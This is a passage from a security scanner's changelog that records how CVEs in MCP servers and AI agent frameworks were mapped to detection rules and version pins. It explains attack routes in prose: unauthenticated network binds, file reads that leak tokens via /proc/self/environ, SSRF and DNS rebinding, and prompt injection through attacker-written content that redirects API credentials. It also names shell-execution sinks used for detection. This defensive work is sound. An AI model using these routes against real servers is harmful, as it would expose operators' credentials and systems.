one `path.join` or `path.resolve` to an fs read or write, and stays silent when
the joined path is containment-checked in between. The scanner's MCP-server
gate also learned Vercel's `createMcpHandler`; without it the file was never
read at all. Measured on the upstream file at `f95d035c`, not only on a
fixture: the full scan that reported nothing now reports all four of its file
tools, each at its `path.join`. Across this repository's own TypeScript the arm
fires nowhere but the positive fixture.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-94044 | 7.3 | 03-lovepreetSingh MCP (private, unversioned) | **Arm added** to `AAK-MCP-015`: a tool argument through `path.join` / `path.resolve` to an fs read or write with no containment check. Positive, negative and not-an-MCP-server fixtures under `tests/fixtures/cves/cve-2026-94044-mcp-route/`. | #787 |

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-77255 | 8.6 | `mcp-atlassian` | No new rule, no new pin. NVD: "the Jira update_issue attachments argument is converted into local paths and routed to the attachment upload implementation without workspace validation." Fixed 0.22.0, this pin's floor; recorded against `AAK-MCP-ATLASSIAN-CVE-2026-73498-001`. | #781 |
| CVE-2026-77262 | 8.6 | `mcp-atlassian` | No new rule, no new pin. NVD: "confluence_upload_attachment accepts an attacker-controlled file_path and does not apply the path restriction added for the earlier download vulnerability." The pin's titular shape, which its source arm reports as well. Fixed 0.22.0. | #782 |
| CVE-2026-77258 | 7.7 | `mcp-atlassian` | No new rule, no new pin. NVD: "upload_attachment in src/mcp_atlassian/confluence/attachments.py accepts a caller-controlled file_path and opens the selected server-local file without restricting it to the workspace." The pin's titular shape, which its source arm reports as well. Fixed 0.22.0. | #783 |
| CVE-2026-77259 | 7.7 | `mcp-atlassian` | No new rule, no new pin. NVD: "confluence_upload_attachment opens a caller-selected server-local file without checking that the resolved path remains in the workspace." The pin's titular shape, which its source arm reports as well. Fixed 0.22.0. | #784 |
| CVE-2026-77242 | 7.5 | `mcp-atlassian` | No new rule, no new pin. NVD: "validate_url_for_ssrf checks a hostname's resolved addresses, but Requests and urllib3 resolve the hostname again when connecting." Fixed 0.22.0; covered by the pin, not claimed against an SSRF rule. | #785 |
| CVE-2026-77246 | 7.4 | `mcp-atlassian` | No new rule, no new pin. NVD: "an HTTP transport deployment with READ_ONLY_MODE=false accepts a request without an Authorization identity and permits attacker-controlled Atlassian service headers, including X-Atlassian-Confluence-Url, to select a public attacker hostname". Fixed 0.22.0; covered by the pin. | #786 |
| CVE-2026-18875 | 7.3 | IBM Financial Transaction Manager (no registry artifact) | **Out of scope**, quoted above. A runtime defect in the vendor's own agent server: no file this scanner reads carries it, and there is nothing to pin. | #788 |
| CVE-2026-77261 | 7.1 | `mcp-atlassian` | No new rule, no new pin. NVD: "_make_ssrf_safe_hook is omitted from JiraFetcher and ConfluenceFetcher sessions created through the basic-auth and oauth_pat branches." Fixed 0.22.0; covered by the pin. | #789 |
| CVE-2026-77253 | 7.1 | `mcp-atlassian` | No new rule, no new pin. NVD: "Jira and Confluence attachment upload tools accept arbitrary local filesystem paths and send the selected bytes to Atlassian." Fixed 0.22.0; covered by the pin. | #790 |

CVE-2026-94044's row sits under its closure note above. It had none until the
arm shipped, because a row is a coverage claim.
CVSS and CWE are from the NVD API; for the eight `mcp-atlassian` records the
scores are GitHub's, as the CNA.

Dispositioned at 2026-09-26T11:43:08Z. Unreleased at the time of writing: this
section carries no version label until the next tag stamps it.

## 2026-09-25 (v0.6.8): five disclosures, four on one package at a floor that already holds, and one runtime gap

The watcher opened five `cve-response` issues at 2026-09-24T21:31Z (#773-#777).
**No new rule and no new pin.** Four are the same package at a fix version this
repository already pins; the fifth is a defect no static shape can reach.

**The four `mcp-atlassian` advisories share one fix commit.** NVD lists them
separately, and the titles read like four different bugs, so they were
cross-read on OSV before deciding: CVE-2026-77244, CVE-2026-77254,
CVE-2026-77243 and CVE-2026-77248 are all closed by
`b041733473f95119dd539542a43c280737a8e460`, shipped as 0.22.0. That is exactly
the floor `AAK-MCP-ATLASSIAN-CVE-2026-73498-001` has carried since the
2026-09-14 wave, so every affected version already fires and nothing moves.
Each is recorded against that pin and against the rule whose shape it is.

Two of them are worth naming for the shape rather than the pin. CVE-2026-77243
is `AAK-MCP-TOOLGATE-ASYMMETRY-001` precisely — a gate applied in `tools/list`
and not rechecked in `tools/call`, in the `ENABLED_TOOLS` family that rule
already names, so a client that knows an excluded tool's name calls it anyway.
CVE-2026-77244 and CVE-2026-77254 are the same inversion as CVE-2026-54446 last
wave: a request arriving with no credential is treated as a reason to supply the
server's own, so the anonymous caller acts as the operator.

**NVD would not serve CVE-2026-77244.** Its API answers `totalResults: 1` with
`resultsPerPage: 0` and an empty array — the record is indexed and its content
is not being returned. The disposition rests on the OSV record instead, whose
summary and fix commit match the watcher's copied text, rather than on the text
alone.

**CVE-2026-77521 (MaxKB) is out of scope**, and the clause is the reason:
"assistants with a tool, MCP tool, skill, or sub-application use
SandboxShellBackend, which exposes an execute shell tool without excluding it
and omits execute from interrupt_on, so human approval is not required." That is
a runtime approval decision inside MaxKB's own backend. Nothing in a repository
this scanner reads expresses it: there is no config file that says
`interrupt_on` omits `execute`. The nearest registry shape,
`AAK-MCP-SANDBOX-SELFDISABLE-001`, is about a tool *schema* exposing an
LLM-settable sandbox-disable parameter, which is a different thing from a
deployment env var (`MAXKB_SANDBOX`) on the vendor's own server; the gosu
wrapper is that vendor's container entrypoint. MaxKB is also on neither PyPI nor
npm, so it is not pinnable either — the same conclusion the pin table's own
header already records for the earlier MaxKB stdio command-injection.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-77521 | 10.0 | MaxKB (no registry artifact) | **Out of scope**, quoted above. A runtime approval gap in the vendor's backend: no config file this scanner reads carries it, and no registry rule covers it. Not pinnable either — MaxKB is on neither PyPI nor npm. Fixed 2.10.5-lts. | #773 |
| CVE-2026-77244 | 10.0 | `mcp-atlassian` | No new rule, no new pin. `AtlassianOpaqueTokenVerifier` accepts a request with no verified identity and `_get_fetcher` falls back to the operator's global credentials. Fixed **0.22.0** — this pin's existing floor. Recorded against `AAK-MCP-ATLASSIAN-CVE-2026-73498-001` and `AAK-MCP-HTTP-NOAUTH-SERVER-001`. NVD's API would not serve this record; dispositioned from OSV. | #774 |
| CVE-2026-77254 | 9.1 | `mcp-atlassian` | No new rule, no new pin. The same credential fallback reached through streamable-http with no per-user identity at all (CWE-306). Same 0.22.0 commit. Recorded against the pin and `AAK-MCP-HTTP-NOAUTH-SERVER-001`. | #775 |
| CVE-2026-77243 | 8.8 | `mcp-atlassian` | No new rule, no new pin. `ENABLED_TOOLS` / `TOOLSETS` applied in `tools/list`, not rechecked in `tools/call` (CWE-862). This is `AAK-MCP-TOOLGATE-ASYMMETRY-001`'s shape exactly, in the env-var family that rule already names; recorded there as well as on the pin. | #776 |
| CVE-2026-77248 | 8.6 | `mcp-atlassian` | No new rule, no new pin. `upload_attachment` takes an unrestricted `file_path`, and on the unauthenticated transport an anonymous caller reads any file the process can and exfiltrates it as an attachment (CWE-22 + CWE-306). The pin's own titular shape, now reachable without credentials. Also recorded against `AAK-MCP-015`. | #777 |

Every fix version was cross-read on OSV; four CVEs, one commit, one release.
CVSS and CWE re-verified against the NVD API for the four it would serve.

Dispositioned at 2026-09-25T10:01:34Z. Unreleased at the time of writing: this section
carries no version label until the next tag stamps it.


## 2026-09-24 (v0.6.8): ten disclosures, four pins, and six artifacts the detector cannot reach

The watcher opened ten `cve-response` issues across 2026-09-15 to 09-18
(#758-#767). All ten are real MCP servers or SDKs — no acronym collisions this
wave either.

**No new shape rule was authored.** Every one of the ten is a class the registry
already owns: an unauthenticated network-bound MCP transport, SSRF through a
caller-supplied destination, a cleartext transport, a path escaping its
confinement root, and an OAuth flow that trusts metadata it never validated.
The work was pins where a pin is possible and `cve_references` where it is not.

**The more useful half is the six that could not be pinned**, and the reason is
the same each time: the vulnerable artifact is not published on a registry this
detector reads, and the name it *is* published under belongs to something else.
`rmcp` is the official Rust MCP SDK on crates.io, and Cargo manifests are
outside `_CANDIDATE_NAMES`; PyPI carries an unrelated `rmcp` on a 0.x line, so a
pin keyed on that name would fire on the wrong software and tell its users to
upgrade to a version their project has never had. `yutu` is a Go module; npm's
`yutu` is a single 0.0.1 release by someone else. ToolHive ships a Go CLI and an
Electron app; npm's `toolhive-mcp` is a third-party client for it, on its own
0.2.x line. Obsidian Web MCP and MCP Documentation Server are not published
under any name that resolves. Each of those is recorded against the rule whose
shape it is, and against nothing else. This is the same trap that produced the
`praisonai` false positive in v0.6.7 — a floor from one project compared against
another project's version line — and the answer is the same: do not pin a name
you have not confirmed is the software.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-54618 | 9.4 | Obsidian Web MCP (no resolvable registry name) | No new rule, no pin. `/oauth/authorize` issues an authorization code with no login, consent or session check, and `/oauth/token` exchanges it for the static `VAULT_MCP_TOKEN`, so an unauthenticated caller reaches `/mcp` and every vault tool including `vault_delete`. Unauthenticated `/oauth/register` also returns `VAULT_OAUTH_CLIENT_SECRET`. Recorded against `AAK-MCP-HTTP-NOAUTH-SERVER-001`, whose shape this is. Fixed 0.2.0. | #758 |
| CVE-2026-54504 | 8.8 | MCP Documentation Server (no resolvable registry name) | No new rule, no pin. `startWebServer` calls `app.listen(PORT)` with no host, binding the unauthenticated document API to every interface, with the Web UI on by default. Recorded against `AAK-MCP-HTTP-NOAUTH-SERVER-001`. Fixed 1.13.1. | #759 |
| CVE-2026-58197 | 8.8 | ToolHive (Go CLI + Electron app) | No new rule, no pin. Containers run without network isolation and can reach `host.docker.internal`, while the ToolHive API and MCP proxy endpoints answer without authentication — so one compromised MCP server reaches its siblings and the control plane without escaping its container. Studio additionally sends `network_isolation: false`, overriding the backend's secure default. Recorded against `AAK-MCP-HTTP-NOAUTH-SERVER-001`. Fixed CLI 0.30.1 / Studio 0.38.0. | #760 |
| CVE-2026-57134 | 8.2 | `praisonai` (npm) | No new rule and **no new pin**. `MCPSecurity.evaluatePolicy()` calls the credential validator only for `api-key` and `bearer`; a `basic` or `oauth` policy accepts any non-empty `Authorization` header and returns an authenticated result. Fixed **1.7.2** — the exact floor `AAK-MCP-PRAISONAI-TS-CVE-2026-57139-001` already carries, so every affected version fires today. Recorded in `cve_references`. | #761 |
| CVE-2026-63127 | 8.2 | `rmcp` (crates.io, the official Rust MCP SDK) | No new rule, no pin — see the note above on the PyPI name collision. The OAuth implementation omits the RFC 9728 `resource` field and accepts protected-resource metadata without confirming the identifier matches the configured server, so a malicious server points a victim at a legitimate authorization server and captures the token that comes back. Recorded against `AAK-OAUTH-008`, which is exactly this. Fixed 2.0.0. | #762 |
| CVE-2026-91988 | 8.1 | `atomic-agents-stack` | **New pin** `AAK-MCP-ATOMICAGENTS-CVE-2026-91988-001`, floor **1.1.0**. Cleartext `http://` accepted for the MCP server-registry catalog, so a man in the middle rewrites it and injects `command`/argv that `MCPClientPool` spawns locally — a transport weakness reaching code execution with no parsing bug in between. Also recorded against `AAK-TRANSPORT-001`, since the cleartext scheme *is* the vulnerability. Same distribution as the 2026-08-16 dashboard traversal that never got a CVE id; different defect. | #763 |
| CVE-2026-54446 | 8.1 | `netlicensing-mcp` | **New pin** `AAK-MCP-NETLICENSING-CVE-2026-54446-001`, floor **0.1.6**. A `/mcp` request carrying none of `x-netlicensing-api-key`, `Authorization: Bearer` or `apikey` passes through `ApiKeyMiddleware`, and `api_key_ctx` then falls back to the operator's `NETLICENSING_API_KEY`. The absence of a credential is treated as a reason to supply the server's own, which inverts the check. Also recorded against `AAK-MCP-HTTP-NOAUTH-SERVER-001`. | #764 |
| CVE-2026-53957 | 7.7 | `@contentful/mcp-server`, `@contentful/mcp-tools` | **New pin** `AAK-MCP-CONTENTFUL-CVE-2026-53957-001` — one rule, **two pins**, because the two packages fix on different version lines (**1.7.19** and **0.4.5**). `export_space`/`import_space` expose `host`, `proxy`, `rawProxy` and `insecure` to LLM-controlled arguments and combine them with `CONTENTFUL_MANAGEMENT_TOKEN`, so a direct call or prompt injection through attacker-written content redirects the Management API request and its `Authorization` header. Tools built through `createToolClient` pin the host from config and are unaffected. **Rotate the token** if an affected version ran: upgrading does not retract one already sent elsewhere. | #765 |
| CVE-2026-50158 | 7.7 | `yutu` (Go module) | No new rule, no pin — npm's `yutu` is an unrelated single 0.0.1 release. `caption-download` takes a caller-controlled `file` and passes it to `os.Create()` without the `pkg.Root` confinement backed by `YUTU_ROOT`, so downloaded bytes land on any writable path. Recorded against `AAK-MCP-015`. Fixed 0.10.9. | #766 |
| CVE-2026-58483 | 7.5 | `mcp-searxng` | **New pin** `AAK-MCP-SEARXNG-CVE-2026-58483-001`, floor **1.7.1**. `checkContentLength()` treats a missing `Content-Length` as an inconclusive preflight, and both the normal and the error path then consume the whole body with `response.text()`, defeating `URL_READ_MAX_CONTENT_LENGTH_BYTES`. The result is handed to `NodeHtmlMarkdown.translate()`, adding CPU to the memory. A preflight header from the peer you are defending against cannot be the only place a limit is applied. | #767 |

Every package and fix version was verified against the live PyPI and npm
registries before shipping, and every CVE re-verified against the NVD API. The
four packages that could be pinned were confirmed to exist at both the
vulnerable and the fixed version; the six that could not were confirmed to be
absent, or present as a different project.

Dispositioned at 2026-09-24T17:43:24Z. Unreleased at the time of writing: this section
carries no version label until the next tag stamps it, which is what
`cve_latency.py --check` now enforces for every section a release has overtaken.


## 2026-09-19 (v0.6.7): ten disclosures, five new pins, and two false positives that had nothing to do with them

The watcher opened ten `cve-response` issues across 2026-09-15 and 09-16
(#745-#754). All ten were in scope — no Apache Storm, no MCP2221, no acronym
collisions. Every one is a real MCP server or agent framework, so the watcher's
keyword bias cost nothing this time.

No new *shape* rule was authored. All ten fall into four classes the registry
already owns — an unauthenticated network-bound MCP transport, SSRF through a
caller-supplied URL, command injection through MCP server config, and path
traversal in a tool argument — so the work was version pins, floors, and
recording the CVEs against the rules whose shape they are.

**The interesting half is what reaching them exposed.** Two false positives in
the pin table, both live on `main`, neither related to this wave:

*A pin had no idea which package registry it was talking about.* `_Pin` matched
on name alone, and names are not unique across registries. PyPI publishes
`praisonai` on a 4.6.x line; npm publishes an unrelated `praisonai` — the
TypeScript agent framework — on 1.7.x. The 4.6.78 floor was therefore compared
against npm's newest release, 1.7.4, found it lower, and reported a
fully-patched install as vulnerable with remediation text naming a version npm
has never published. `_Pin.ecosystem` now scopes a pin to `py` or `js`, and a
manifest whose registry is not knowable from its filename — an `mcp.json` can
name either — still matches every pin, so the scoping only ever removes a claim
we could not make. `marimo` and `omnigent` were scoped at the same time: the
file's own header called an old-npm-`marimo` hit "the accepted cost" of covering
three real pip CVEs, and there is no longer a cost to accept.

*A bare package name matched inside its own scoped sibling.* `_mk_re("frontmcp")`
matched the `frontmcp` in `"@frontmcp/adapters": "1.5.7"`, captured no version
because `/adapters` follows the name, and `_fires` reads a missing version as
"unpinned" — so a patched sibling was reported. The scan loop breaks on the
first pattern that *matches*, not the first that *fires*, so the unscoped name
also shadowed the scoped pattern that would have read the version correctly.
`_mk_bare_re` excludes `@` on the left and `/` on the right. The same pair
existed for `better-auth` / `@better-auth/oauth-provider` and was also live: a
patched `@better-auth/oauth-provider@1.6.13` reported as unpinned. A test now
fails if any future pin names both a bare package and its scoped sibling without
guarding the bare one.

One smaller contract fix in the same file: `scan()` added a path to its
`scanned` set only when that file produced a finding, so `files_scanned` counted
matches rather than files read and a clean repository looked unscanned. Same
class as the eight scanners corrected in v0.6.6.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-59971 | 10.0 | `mysql-mcp-server` | **New pin** `AAK-MCP-MYSQLMCP-CVE-2026-59971-001`, floor 0.4.2. `MCP_TRANSPORT=sse` builds `SseServerTransport` with neither `security_settings` nor `enable_dns_rebinding_protection`, the Starlette routes carry no auth, and the bind is 0.0.0.0 — so `execute_sql` is reachable directly or by DNS rebinding. Also recorded against `AAK-MCP-HTTP-NOAUTH-SERVER-001`. | #745 |
| CVE-2026-53710 | 10.0 | `mcp-contextforge-gateway` | No new rule and no new pin. `python_sandbox_server` exposes raw `getattr` through `safe_builtins` and omits the `_getattr_` guard, so runtime-built dunder names traverse to `subprocess.Popen`. Fixed 1.0.2 — **below** the existing 1.0.9 floor, so every affected version already fires. Recorded in `cve_references`. | #746 |
| CVE-2026-57139 | 9.8 | `praisonai` (npm, TypeScript) | **New pin** `AAK-MCP-PRAISONAI-TS-CVE-2026-57139-001`, floor 1.7.2. `MCPServer.startHttp()` binds with no host restriction and dispatches every POST without auth. This is the CVE that surfaced the registry collision above: it could not be pinned at all until `_Pin` learned which registry it meant. | #747 |
| CVE-2026-59973 | 8.5 | `mcp-from-openapi`, `frontmcp`, `@frontmcp/adapters` | **New pin** `AAK-MCP-FROMOPENAPI-CVE-2026-59973-001`, floor 2.5.0, because `mcp-from-openapi` runs a 2.x line the `frontmcp` pin's 1.5.7 floor cannot express. The `frontmcp` half was fixed at 1.5.0, already under that floor; the pin gained the `@frontmcp/adapters` name it was missing. | #748 |
| CVE-2026-91931 | 8.5 | `flowise` | **New pin** `AAK-MCP-FLOWISE-CVE-2026-91931-001`, floor 3.1.4. npx package names in `mcpServerConfig` invoke npx on attacker-chosen packages. | #749 |
| CVE-2026-91932 | 8.5 | `flowise` | Same pin, same 3.1.4 release. A clean filename in `args` plus a controlled `cwd` bypasses the path validation. One floor, two CVEs. | #753 |
| CVE-2026-61560 | 9.8 | `@zereight/mcp-gitlab` | **New pin** `AAK-MCP-GITLAB-ZEREIGHT-CVE-2026-61560-001`. `SSE=true` exposes every tool unauthenticated and `upload_markdown` reads any local file, so `/proc/self/environ` yields `GITLAB_PERSONAL_ACCESS_TOKEN`. The default for Docker deployments. Fixed 2.1.27. | #750 |
| CVE-2026-61559 | 9.6 | `@zereight/mcp-gitlab` | Same pin. `ENABLE_DYNAMIC_API_URL=true` trusts `X-GitLab-API-URL` as the outbound base URL with no allowlist while still attaching the victim's `Private-Token`. Fixed 2.1.27. | #752 |
| CVE-2026-61568 | 9.6 | `@zereight/mcp-gitlab` | Same pin, and it is this one that sets the floor at **2.1.30**: the Streamable HTTP endpoint has no effective Host/Origin allowlist, so DNS rebinding reaches MCP init. 2.1.27 does not close it. | #751 |
| CVE-2026-54549 | 8.3 | `meta-ads-mcp` | **Floor raised 1.0.109 to 1.0.115.** `upload_ad_image` hands an attacker-controlled `image_url` to `try_multiple_download_methods()`, where `httpx.AsyncClient` runs `follow_redirects=True` and validates neither scheme, host nor resolved IP, and Meta credential validation happens only after the download. The fix is above the old floor, so 1.0.109 through 1.0.114 were vulnerable and silent — the case a `cve_references` line cannot cover. | #754 |

Every package and fix version was verified against the live PyPI and npm
registries before shipping, and every CVE re-verified against the NVD API
(the HTML detail pages are JS-rendered and unusable for this).

Dispositioned at 2026-09-19T04:59:40Z, shipped in v0.6.7.


## 2026-09-16 (v0.6.6): ten disclosures, one new rule, four out of scope

The watcher opened ten `cve-response` issues across 2026-09-14 and 09-15
(#732-#741). Six were in scope. The four that were not are the more
interesting half.

**Four Apache Storm advisories, out of scope.** CVE-2026-82439 (DRPC memory
exhaustion), CVE-2026-82428 (blob-key collision), CVE-2026-82427
(`topology.blobstore.map` path traversal) and CVE-2026-82429 (setuid
worker-launcher TOCTOU) are all Apache Storm, a distributed stream processor.
None of it is MCP or an agent pipeline. They matched because every one of those
advisories credits "the ASF, found using Claude agents to study the security of
open-source projects": the watcher matched the word "agents" in an
acknowledgement line. That is the same collision as CVE-2026-89622, where
MCP2221, a Microchip USB-to-I2C bridge, matched on the acronym. Right bias for
a watcher, wrong answer for a rule, and no rule records them.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-57124 | 9.8 | `praisonai` | No new rule. Unauthenticated `POST /api/mcp/connect` with caller-controlled `command`/`args` into `StdioMCPClient` and a 0.0.0.0 bind, which is `AAK-MCP-PRAISONAI-CVE-2026-61427-001`'s own shape. Fixed 4.6.59, below the existing 4.6.78 floor, so every affected version already fires. Recorded in `cve_references`. | #732 |
| CVE-2026-73496 | 7.7 | `mcp-atlassian` | No new rule. Same unconfined `file_path`, this time in `jira_update_issue`. Fixed 0.22.0, the existing floor exactly. | #737 |
| CVE-2026-73497 | 6.5 | `mcp-atlassian` | No new rule. `X-Atlassian-*-Url` resolved at middleware time and again at connect time with no IP pinning, so a rebinding name reaches cloud metadata. Same 0.22.0 fix release. | #740 |
| CVE-2026-55837 | 6.8 | `dbt-mcp` | **Floor raised 1.17.1 to 1.20.0.** The local OAuth helper serves `GET /dbt_platform_context` unauthenticated with no Host validation, handing access and refresh tokens to anything reaching `127.0.0.1:6785`, and the missing `TrustedHostMiddleware` opens it to DNS rebinding. The fix is above the old floor, so 1.17.1 through 1.19.x were vulnerable and silent: this is the case a `cve_references` line cannot cover. | #739 |
| CVE-2026-55253 | 7.7 | `langgraph-checkpoint-mongodb`, `langgraph-store-mongodb` | **Two new pins on the existing rule.** The same `$`-prefixed-key NoSQL injection as CVE-2026-48121, but in the PyPI distributions; the existing pin names the npm `@langchain/...` package and could not see either. Floors 0.3.0 and 0.4.0. | #738 |
| CVE-2026-55235 | 5.9 | `langgraph-api` | **New rule** `AAK-MCP-LANGGRAPH-API-CVE-2026-55235-001`. A relative webhook target delivered over the in-process loopback transport skips the external auth context, so an authenticated user can create or modify a run on another user's thread. Floor 0.10.0. | #741 |

Dispositioned at 2026-09-15T18:38:33Z, shipped in v0.6.6.

## 2026-09-14 (v0.6.5): two disclosures, no new rules

Both `cve-response` issues from this wave (#727, #728) map onto rules that
already existed. They are recorded together because they arrived looking like
two different bugs and are largely one: an MCP server on an HTTP transport,
bound to every interface, with nothing asking the caller who they are.

CVE-2026-90617 is the one that needed code. It is filed as os command
injection, and it is that, but upstream issue #90 puts the root cause first:
`interface/main.py` defaults `--host` to `0.0.0.0` and the Streamable-HTTP
transport is built with no middleware, which is what makes `run_task`
reachable at all. So the CVE is attached to both halves. Reaching the sink
also exposed a real gap: `AAK-TAINT-001` has always claimed "os.system(),
subprocess, or similar shell execution functions", but its sink set held only
the blocking `subprocess` spellings, so `asyncio.create_subprocess_shell`, the
call PentestAgent actually uses, went straight through it. That set now
carries the asyncio form and the two `subprocess` shell helpers.
`asyncio.create_subprocess_exec` is deliberately still not a sink: it takes an
argv list and never reaches a shell, so treating it as one would report every
correctly-fixed server in the corpus.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-90617 | 7.3 | `pentestagent` (rolling release, no pinnable version) | No new rule. `CVE-2026-90617` -> `AAK-TAINT-001` (parameter to shell sink) and `-> AAK-MCP-HTTP-NOAUTH-SERVER-001` (the unauthenticated 0.0.0.0 transport that makes it reachable). `AAK-TAINT-001` gained `asyncio.create_subprocess_shell`, `subprocess.getoutput` and `subprocess.getstatusoutput` as sinks, because it did not fire on the real shape. Positive and negative fixtures added. | #728 |
| CVE-2026-38924 | 2.9 | `serena` (Oraios AI, before 1.0.0) | No new rule and no detector change. `CVE-2026-38924` -> `AAK-MCP-HTTP-NOAUTH-SERVER-001`. The rule is shape-based rather than vendor-gated, so a Serena-style entry point already satisfied its bind-all-plus-no-auth predicate; verified with a fixture rather than assumed. Upstream fixed it by defaulting to localhost (commit b00ae292). | #727 |

Dispositioned at 2026-09-14T12:52:09Z, shipped in v0.6.5.

### CVE-2026-90898 (#729): deferred 2026-09-14, closed 2026-09-15

A third issue opened the same day, after the two above were already in flight:
CVE-2026-90898 (maximhq/bifrost, CVSS 9.8, CWE-284/306). Bifrost registers MCP
clients through a management API; a stdio client is a command plus args, and
the gateway starts that program the moment the client is added. The default is
`governance.auth_config.is_enabled=false`, so one unauthenticated
`POST /api/mcp/client` runs a program as the gateway user. Fixed in
`transports/v2.1.0`.

The shape is one this project already describes in three places:
`AAK-MCP-011` (remote MCP handler with no auth middleware),
`AAK-MCP-HTTP-NOAUTH-SERVER-001` (network-bound MCP transport with no inbound
credential), and the `AAK-MCP-STDIO-CMD-INJ-00x` family (stdio client
parameters built from network-controlled input).

None of them fire on it. That was measured, not assumed: a faithful Bifrost
shaped project, a Go handler that decodes a JSON body and calls
`exec.Command(req.StdioCommand, req.StdioArgs...)` beside a config with
`is_enabled: false` and an `0.0.0.0` bind, produces **zero findings** from a
full `run_scan`. The STDIO family has Python, TypeScript, Java and Rust arms
and no Go arm; the no-auth config pass wants a placeholder secret rather than
an auth-disabled flag; and there is no `go.mod` pin surface, so the fixed
version cannot be asserted either.

So the CVE is **not** added to those rules' `cve_references`. Recording
coverage that does not exist is worse in a scanner than recording none: it is
the same class of drift as a stale count, except the number that rots is a
security claim. #729 is labelled `cve-deferred` with a target date, and the
missing Go arm is tracked separately.

**Closed 2026-09-15 (#731).** Both halves shipped, and the deferral is closed
here rather than left standing beside its own fix.

`AAK-MCP-STDIO-CMD-INJ-005` is the Go arm the family was missing. It is
modelled on the Rust arm and carries the Rust arm's posture verbatim: regex and
proximity, not data-flow analysis, stated in the rule text rather than implied.
One precision guard earns its place, a string literal in argv[0], because the
binary being chosen server-side is exactly what a patched handler looks like
and without it the arm reports every server that decoded a request body in the
preceding 2 KB.

`AAK-MCP-NOAUTH-DEFAULT` gains a disabled-auth config arm. It wanted a
placeholder secret plus a non-loopback bind; Bifrost's config carries no secret
at all, only `governance.auth_config.is_enabled: false`, which is the same idea
spelled differently and matched nothing.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-90898 | 9.8 | `bifrost` (`transports`, Go; fixed `transports/v2.1.0`) | **New rule** `AAK-MCP-STDIO-CMD-INJ-005` (Go arm of the STDIO command-injection family) plus a disabled-auth config arm on `AAK-MCP-NOAUTH-DEFAULT`. Positive and negative fixtures under `tests/fixtures/cves/cve-2026-90898-bifrost/`, the negative being the `transports/v2.1.0` posture so the arm cannot report every patched server. | #729, #731 |

Benign-slice false positives are unchanged at 0 of 1 across 536 servers. That
number is evidence for the config arm, which reads exactly the MCP config JSON
the slice is made of, and is **not** evidence for the Go arm: the slice
contains no Go source, so it never exercises it. The Go arm's precision
controls are unit tests in `tests/test_cve_2026_90898_bifrost.py` instead, and
saying which of the two the benchmark covers seemed better than quoting an
unchanged number at both.

Shipped at 2026-09-15T17:30:41Z in v0.6.6.


## 2026-09-12 (v0.4.0): eight disclosures, one new rule

The 2026-09-09..11 wave opened eight `cve-response` issues (#707–#714). Seven
were in scope and six of those needed **no new rule**, because the pin table
already covered the packages. Recorded because the reflex on a queue this size
is to write eight rules.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-87911 | 9.6 | `awslabs.postgres-mcp-server` | Nothing in the version logic — the 1.1.7 floor already covered it. The rule's **threat description** changed: `COPY ... TO PROGRAM` OS command injection reachable by an unauthenticated actor, not the read-only-scope bypass the rule previously described. Severity MEDIUM → CRITICAL. | #707 |
| CVE-2026-78573 | 9.8 | `mcp-contextforge-gateway` | Default credentials, 1.0.0–1.0.7, already under the 1.0.9 floor. Severity HIGH → CRITICAL. | #711 |
| CVE-2026-85025 | 9.8 | `langflow` | Floor 1.11.3 → **1.11.6** | #710 |
| CVE-2026-78575 | 8.8 | `langflow` | same floor | #712 |
| CVE-2026-81941 | 8.8 | `langflow` | same floor | #713 |
| CVE-2026-88938 | 6.5 | `knowns` | Floor **removed** — presence-only | #709 |
| CVE-2026-87913 | 5.9 | `awslabs.security-agent-mcp-server` | **New rule** `AAK-MCP-AWSSECAGENT-CVE-2026-87913-001` | #708 |

**#714 closed as out of scope.** CVE-2026-89622 is a use-after-free in the Linux
kernel's `HID: mcp2221` driver. MCP2221 is a Microchip USB-to-I2C bridge chip.
The acronym collides with Model Context Protocol and nothing else does. The
watcher matched the string, which is the right bias for a watcher and the wrong
answer for a rule.

**`knowns` has no fix.** CVE-2026-88938 is scoped "through 0.33.0", and 0.33.0
is the newest release on npm (published 2026-09-05). A floor would have been a
fiction, so the pin became presence-only — the permanent state until upstream
ships something, matching `postgres-mcp` and `mcp-florence2`. That exposed a
latent bug: `_fires` returned True on `floor is None` **before** checking the
`introduced` bound, which was unreachable while no presence-only pin carried
one. `knowns` is the first that does, and it needs the 0.1.1 bound to stay off
an unrelated PyPI `knowns` stub whose only release is 0.1.0. Without reordering
the check, converting the pin would have revived a false positive that a comment
in the table explicitly documents preventing.

**Two floors were wrong in opposite directions.** Langflow's 1.11.3 was calling
1.11.3, 1.11.4 and 1.11.5 patched when three advisories scope them as affected;
1.11.6 exists and is the real floor. `knowns`' 0.30.0 was calling every release
from 0.30.0 up patched when no patched release exists at all. Both were found by
checking the registry rather than the advisory prose.

## 2026-09-09 (v0.3.99): the first JVM entry in the pin surface

CVE-2026-53937 is the first CVE this repository has covered on a Gradle/Maven
coordinate, and the reason it took a new module rather than a new row is worth
recording. `mcp_cve_pins_2026_07` is the pin table, and its `_CANDIDATE_NAMES`
reads Python and npm manifests only — its own docstring records the cost of that
("the crates.io twin `codewhale-tui` has the same defect but Cargo manifests are
not in `_CANDIDATE_NAMES`", and "ArcadeDB on Maven" sits in the handled-elsewhere
list). Widening that tuple would put roughly sixty unrelated package regexes to
work against `pom.xml` and `build.gradle` for the sake of one CVE, which buys
false-positive surface rather than coverage. `jvm_mcp_sdk_pins.py` is the narrow
alternative: JVM manifests, MCP SDK coordinates, nothing else.

**Version resolution was the actual work.** A JVM coordinate rarely carries its
version inline any more, so a matcher that only reads `group:artifact:version`
would miss most real projects. Four forms are resolved: a Gradle KTS `val`, a
Groovy inline coordinate, a version catalog's `version.ref` against
`[versions]`, and Maven's `${property}` against `<properties>`. The catalog arm
shipped broken in its first draft and was caught by the fixtures — one regex with
a lazy `[^\n]*?` and an optional trailing version group matches happily with that
group empty, so every catalog resolved to "no version" and the arm silently never
fired. Splitting coordinate-match from version-match removed the ambiguity. That
